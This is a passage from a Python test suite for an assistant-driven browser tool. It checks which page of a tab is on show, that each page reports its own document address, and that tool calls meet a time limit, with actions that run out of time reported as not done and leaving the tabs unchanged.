    m = __import__("re").search(r"linux_dmabuf_get_surface_feedback\(struct wl_client \*client,[^)]*\)\s*\{(.*?)\n\}", after, __import__("re").S)
    check("get_surface_feedback creates the feedback object for its id (the default feedback), as "
          "get_default_feedback does", bool(m) and "linux_dmabuf_create_feedback(client, dmabuf_resource, "
          "dmabuf_feedback_id);" in m.group(1) and "wl_resource_create(client, &zwp_linux_dmabuf_feedback_v1_interface"
          in after, m.group(1) if m else after[-400:])




def late_answers():
    """What a page says of its own address (a page that answers late is otherbrowser_engine_cases's and the link's)."""
    js = open(os.path.join(EXT, "src", "reader.js")).read()
    # (20 Dec 2026, review: the engine's address of a page is the address on its way, or one that failed or was
    # stopped, not the document's: an about:blank a page wrote a form into, then sent to bank.example, would have said
    # bank.example. An error page says about:blank until the extension can tell cog's error document apart for sure)
    check("the page's address is always the document's own (never the engine's active address)",
          "__falkenPageUri" not in js
          and js.count("url: location.href") == 4)


def on_show_choice():
    """Which page of a tab is on show: the one the engine says is visible first (a popup on top; its opener under it,
    hidden, even when it reloaded later and has the newer stamp), then the one not hidden, then the newest."""
    import importlib.util
    sys.path[:0] = [os.path.join(OVERLAY, "lib"), os.path.join(OVERLAY, "lib", "falken", "apps", "browser")]
    spec = importlib.util.spec_from_file_location(
        "browser_app_choice", os.path.join(OVERLAY, "lib", "falken", "apps", "browser", "browser_app.py"))
    app = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(app)
    hellos = {"opener": {"ok": True, "hidden": True, "shown": False, "stamp": 300},
              "popup": {"ok": True, "hidden": False, "shown": True, "stamp": 200},
              "back": {"ok": True, "hidden": True, "stamp": 100}}
    app.page_keys = lambda tab: list(hellos)
    app.fx_hello = lambda p: hellos[p]
    check("the page on show is the popup, though its opener reloaded under it later",
          app.pages("t1")[0][0] == "popup", app.pages("t1"))
    hellos["opener"] = {"ok": True, "hidden": False, "shown": True, "stamp": 400}
    del hellos["popup"]
    check("when the popup is gone the opener is on show again", app.pages("t1")[0][0] == "opener")
    hellos.update(old={"ok": True, "hidden": False, "stamp": 500})
    check("a page of an older extension (no 'shown') still counts by hidden and stamp",
          app.pages("t1")[0][0] == "old")


def fresh_app(name):
    """The application loaded again, with no sway (its own constants, for the cases that change them)."""
    spec = importlib.util.spec_from_file_location(
        name, os.path.join(OVERLAY, "lib", "falken", "apps", "browser", "browser_app.py"))
    app = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(app)
    app.sway_ready = lambda: False
    return app


def call_deadline():
    """One tool call of the browser answers inside the host's limit for a request (26 Dec 2026: a slow window, then a
    slow page and a slow reader, added up to "the application did not answer within 30 s"). The application in this
    process, its waits' total made short; the page's reader does not answer (FoxExt.silent_ops)."""
    sys.path[:0] = [os.path.join(OVERLAY, "lib"), os.path.join(OVERLAY, "lib", "falken"),
                    os.path.join(OVERLAY, "lib", "falken", "apps", "browser")]
    from falken import mcp
    import inspect

    def load():
        return fresh_app("browser_app_deadline")

    host = inspect.signature(mcp.Client).parameters["timeout"].default
    app = load()
    check("one call's waits end well inside the host's limit for a request", app.CALL_WAIT <= host - 5,
          (app.CALL_WAIT, host))
    check("outside a tool call a wait is whole", app.left(20) == 20 and app.left(20, 5) == 20)

    def timed(fn, *a, **kw):
        t0 = time.monotonic()
        r = fn(*a, **kw)
        return r, time.monotonic() - t0

    def silent(ops, fn, *a, **kw):
        ENV.fox.silent_ops.add(ops)
        try:
            return timed(fn, *a, **kw)
        finally:
            ENV.fox.silent_ops.clear()

    for what, ops, want in (("a silent reader", "read", "PAGE_NOT_ANSWERING"),
                            ("a page that says nothing at all", "hello", "PAGE_NOT_READY")):
        close_all()
        app = load()
        app.CALL_WAIT, app.READ_KEEP = 4, 1
        r, took = silent(ops, app.open_, "https://shop.example/", new_tab=True)
        check(f"open in a new tab, {what}: said before the call's time is over", r.code == want
              and took < 6 and not app._CALL, (r.code, r.hint, took))

    close_all()
    app = load()
    app.ASK_WAIT = 1
    r, took = silent("read", app.open_, "https://shop.example/", new_tab=True)
    check("a reader slower than one answer's time, after an open: not answering, try again",
          r.code == "PAGE_NOT_ANSWERING" and "Try again" in r.hint, (r.code, r.hint, took))
    real = app.read_page

    def unread(tab=None, more=False):
        raise app.BrowserError("PAGE_NOT_ANSWERING", "The page does not answer.", {"error": "late"})
    app.read_page = unread
    r, took = timed(app.read)
    app.read_page = real
    check("browser.read itself says what it said before", r.code == "PAGE_NOT_ANSWERING", (r.code, r.hint))
    app.CALL_WAIT = 3
    app.ASK_WAIT = 5
    r, took = timed(app.tabs)
    check("the list of tabs answers in time too", r.ok and took < 5, (r.code, took))
    ENV.stop_fox()
    r, took = timed(app.read)
    check("a browser that ended is said not to be open", r.code == "BROWSER_NOT_OPEN", (r.code, r.hint, took))

    close_all()
    app = load()
    r, took = timed(app.open_, "https://shop.example/", new_tab=True)
    check("and a page that answers opens as before", r.ok and r.data["title"] == "Shop", (r.code, r.hint, took))
    r, took = timed(app.follow, 1)
    check("and a link is followed as before", r.ok and r.data["title"] == "Sign in", (r.code, r.hint, took))
    close_all()


def call_deadline_acts():
    """What the deadline must never do (26 Dec 2026, review): send what it cannot wait for, answer ok about the page
    before, or call a slow link not installed. Time already used is made by moving the call's
    end."""
    app = fresh_app("browser_app_acts")

    @contextlib.contextmanager
    def used(seconds):
        app._CALL.append({"until": time.monotonic() + app.CALL_WAIT - seconds})
        try:
            yield
        finally:
            app._CALL.clear()

    def code(fn, *a, **kw):
        try:
            r = fn(*a, **kw)
        except app.BrowserError as e:
            return e.code
        return getattr(r, "code", r)

    check("the two limits of a call under the host's 30 s, and every act inside them", app.CALL_WAIT == 25
          and app.HARD_WAIT == 28 and max(app.FX_LINK_WAIT + app.FX_BUSY_WAIT,
                                         app.ASK_WAIT + 2 + app.PRESS_SETTLE) <= 16)

    close_all()
    first = app.open_("https://shop.example/", new_tab=True)
    check("(the page for the cases of acting is open)", first.ok, (first.code, first.hint))
    tab = app.current_tab()
    page = app.on_show(tab)[0]
    acts = ("fill", "press")
    before, went = reached(acts), len(ENV.fox.tabs_answers)
    with used(app.HARD_WAIT - 8):   # (8 s to the hard limit: under a press's 10)
        r = code(app.ask, page, {"op": "press", "n": 6, "ticket": "x"})
    check("press with too little time left: not answering, and nothing reaches the page", r == "PAGE_NOT_ANSWERING"
          and reached(acts) == before, (r, reached(acts)))
    with used(app.HARD_WAIT - 4):
        got = [code(app.ask, page, {"op": "fill", "n": 4, "text": "a"}),
               code(app.fx_control, "go", tab=tab, url="https://shop.example/login"),
               code(app.fx_control, "switch", tab=tab), code(app.fx_control, "close", tab=tab),
               code(app.fx_control, "create", url="https://shop.example/", active=True)]
        check("fill, navigation, switching, closing and opening a tab: none done with 4 s left",
              got == ["PAGE_NOT_ANSWERING"] * 5 and len(ENV.fox.ftabs) == 1 and reached(acts) == before
              and len(ENV.fox.tabs_answers) == went, (got, reached(acts), ENV.fox.tabs_answers[went:]))
    sent = []
    real_control = app.control
    app.control = lambda req, timeout=5, cut=True: sent.append((timeout, cut)) or {"ok": True, "answer": {"ok": True}}
    with used(app.CALL_WAIT - 10.5):
        app.ask(page, {"op": "press", "n": 6, "ticket": "x"})
    app.control = real_control
    check("once sent, a press is waited for whole", sent == [(app.ASK_WAIT + 2, False)], sent)

    old = ("p", {"ok": True, "url": "https://old.example/", "stamp": 1, "state": "complete"})
    real_on_show = app.on_show
    app.on_show = lambda t=None: old
    with used(19):
        r = code(app.settled, tab, old[1])
    check("19 s used and the page did not change: not ready, never the old page as the new one",
          r == "PAGE_NOT_READY", r)
    with used(app.CALL_WAIT):
        r = code(app.settled, tab, {"url": "https://other.example/", "stamp": 0})
    check("a page that did change is given", r == old, r)
    check("with the whole wait, the page that did not change is given as before",
          app.settled(tab, old[1], wait=0.3) == old)
    app.on_show = real_on_show

    # The view is never cut (a missed answer would read as no tab), and an open with no time left for the page still
    # looks at the browser and says its tab stayed behind
    cuts = []
    app.control = lambda req, timeout=5, cut=True: cuts.append(cut) or {"ok": False, "error": "TIMEOUT"}
    app.firefox_on = lambda: True
    with used(app.CALL_WAIT):
        r = code(app.fx_view)
    check("the browser's view is asked whole even with no time left, and no answer is said as one",
          r == "PAGE_NOT_ANSWERING" and cuts == [False], (r, cuts))
    app.control = real_control

    ran, saved = [], {}
    fakes = dict(by_assistant=lambda: True,
                 fx_started=lambda stay=False: ({"pid": 4242, "current": "f1", "tabs": []}, True),
                 fx_create=lambda url: ("f2", False), sway_ready=lambda: True, sway_run=ran.append,
                 desktop_fields=lambda pid: {})

    def late(tab, before=None, wait=20, keep=5):
        raise app.BrowserError("PAGE_NOT_READY", "The page has not come yet: try browser.read in a moment.")
    fakes["settled"] = late
    for name, fn in fakes.items():
        saved[name] = getattr(app, name)
        setattr(app, name, fn)
    r = app.open_("https://shop.example/")
    check("the browser just started, its page not come in time: not ready, its window looked at, the tab said behind",
          r.code == "PAGE_NOT_READY" and app.FX_BEHIND in r.hint and ran == ["[pid=4242] focus"]
          and app.load_state().get("fx_behind") == "f2", (r.code, r.hint, ran))

    def refused(url):
        e = app.not_answering("BUSY")
        e.refused = True
        raise e
    app.fx_create = refused
    ran.clear()
    r = app.open_("https://shop.example/")
    check("no time for the new tab: its window looked at, and the next open makes a new one",
          r.code == "PAGE_NOT_ANSWERING"
          and ran == ["[pid=4242] focus"] and app.load_state().get("fx_fresh") is True, (r.code, ran))
    for name, fn in saved.items():
        setattr(app, name, fn)
    st = app.load_state()
    st.pop("fx_fresh", None)
    st.pop("fx_behind", None)
    app.save_state(st)

    # A link that is there but slow is not "not installed"
    real_left = app.left
    app.control = lambda req, timeout=5, cut=True: (_ for _ in ()).throw(OSError("slow"))
    app.left = lambda wait, keep=0: 0.3
    with used(app.CALL_WAIT):
        r = code(app.ensure_link)
    check("a running link that does not answer in the call's time: not answering, not 'not installed'",
          r == "PAGE_NOT_ANSWERING", r)
    app.control, app.left = real_control, real_left
    close_all()


def call_deadline_refusals():
    """What is refused for lack of time is said as not done, never as a page coming: after each kind of refusal the
    page, the tabs and what reached the engine are as they were, and the next read is the page from before. And the two
    limits: a browser that took long to start still gets its new tab."""
    app = fresh_app("browser_app_refusals")
    close_all()
    app.open_("https://shop.example/", new_tab=True)
    app.open_("https://shop.example/login", new_tab=True)
    before = app.read()
    acts = ("fill", "press")
    app.tabs()   # (the numbers of the cases below)
    fox = ENV.fox
    ids, front, did = sorted(fox.ftabs), fox.active, reached(acts)
    ops = lambda: [m["tabs"] for m in fox.tabs_answers if m["tabs"] != "list"]  # noqa: E731
    went = ops()
    full = app.HARD_WAIT
    check("(two tabs, the sign-in page on show)", before.ok and len(ids) == 2 and before.data["title"] == "Sign in",
          (before.code, ids))

    for what, fn in (
            ("a fill", lambda: app.fill(1, "a@b.example")),
            ("a press", lambda: app.press(4, ticket="x")),
            ("an address in the same tab", lambda: app.open_("https://shop.example/")),
            ("a new tab", lambda: app.open_("https://shop.example/", new_tab=True)),
            ("closing a tab", lambda: app.tabs(close=2)),
            ("switching tabs", lambda: app.tabs(switch=1))):
        app.HARD_WAIT = 4
        r = fn()
        app.HARD_WAIT = full
        after = app.read()
        check(f"no time for {what}: said as not done, and everything is as before", r.code == "PAGE_NOT_ANSWERING"
              and sorted(fox.ftabs) == ids and fox.active == front and after.ok
              and after.data["url"] == before.data["url"] and ops() == went and reached(acts) == did,
              (r.code, r.hint, after.code, ops()[len(went):]))
    real = dict(control=app.control)

    busy = []
    app.control = lambda req, timeout=5, cut=True: busy.append(time.monotonic()) or {"ok": False, "error": "BUSY"}
    t0 = time.monotonic()
    app.fx_request({"op": "firefox", "tabs": "close"})
    check("a busy browser is asked again only within FX_BUSY_WAIT of the first request",
          len(busy) > 1 and busy[-1] - t0 <= app.FX_BUSY_WAIT + 0.3, [t - t0 for t in busy])

    view = {"pid": 4242, "current": "f1", "tabs": []}
    made = []

    def link(req, timeout=5, cut=True):
        made.append((req.get("tabs"), timeout))
        return {"ok": True, "answer": {"ok": True, "tab": "f2", "active": True}}

    def slow_start(stay=False):
        app._CALL[0]["until"] -= 14   # (14 s used by the browser starting)
        return view, True
    page = {"ok": True, "url": "https://shop.example/", "title": "Shop", "text": "Welcome", "items": []}
    app.control = link
    app.firefox_on = app.by_assistant = lambda: True
    app.may = lambda tab, kind: True   # (this request may act on the tab: tests/grant_cases.py has the refusals)
    app.fx_started = slow_start
    app.settled = lambda tab, before=None, wait=20, keep=5: ("p", page)
    app.read_page = lambda tab=None, more=False: page
    app.desktop_fields = lambda pid: {}
    r = app.open_("https://shop.example/")
    check("a browser that took 14 s to start still gets its new tab, waited for whole (14 + 12 is under 28)",
          r.ok and r.data["url"] == "https://shop.example/" and made == [("create", app.FX_LINK_WAIT)],
          (r.code, r.hint, made))

    st = app.load_state()
    st["fx_behind"] = "f9"
    app.save_state(st)
    made.clear()
    app.fx_started = lambda stay=False: (view, False)
    app.on_show = lambda tab=None: ("p", page)
    app.HARD_WAIT = 4
    r = app.open_("https://shop.example/cart")
    check("a refused go: said as not done, nothing sent, the warning about the tab behind kept",
          r.code == "PAGE_NOT_ANSWERING" and made == [] and app.load_state().get("fx_behind") == "f9",
          (r.code, made, app.load_state()))
    st = app.load_state()
    st.pop("fx_behind", None)
    app.save_state(st)
    close_all()


def end_child(c):
    """Ends one program this suite started."""
    try:
        if isinstance(c, oe.FoxExt):
            c.close()
            c.kill_fox()
            c.kill_host()
        elif isinstance(c, int):
            oe.obb.kill_ours(c)
        elif isinstance(c, subprocess.Popen) and c.poll() is None:
            c.kill()
    except OSError:
        pass


def main():
    try:
        commands()
        by_hand()
        chat = tools()
        sess = addresses(chat)
        tainted(chat, sess)
        tabs_taint(chat, sess)
        firefox_read(chat, sess)
        word_cases()
        judged()
        follow_links(chat)
        follow_after_read(chat)
        general_addresses(chat)
        tabs_ticket(chat)
        downloads(chat)
        on_show_choice()
        late_answers()
        call_deadline()
        call_deadline_acts()
        call_deadline_refusals()
        image()
    finally:
        ENV.stop_fox()
        for c in oe.CHILDREN + oe.obb.CHILDREN:
            end_child(c)
    print(f"{TOTAL - len(FAILED)}/{TOTAL} passed")
    return 1 if FAILED else 0


if __name__ == "__main__":
    sys.exit(main())
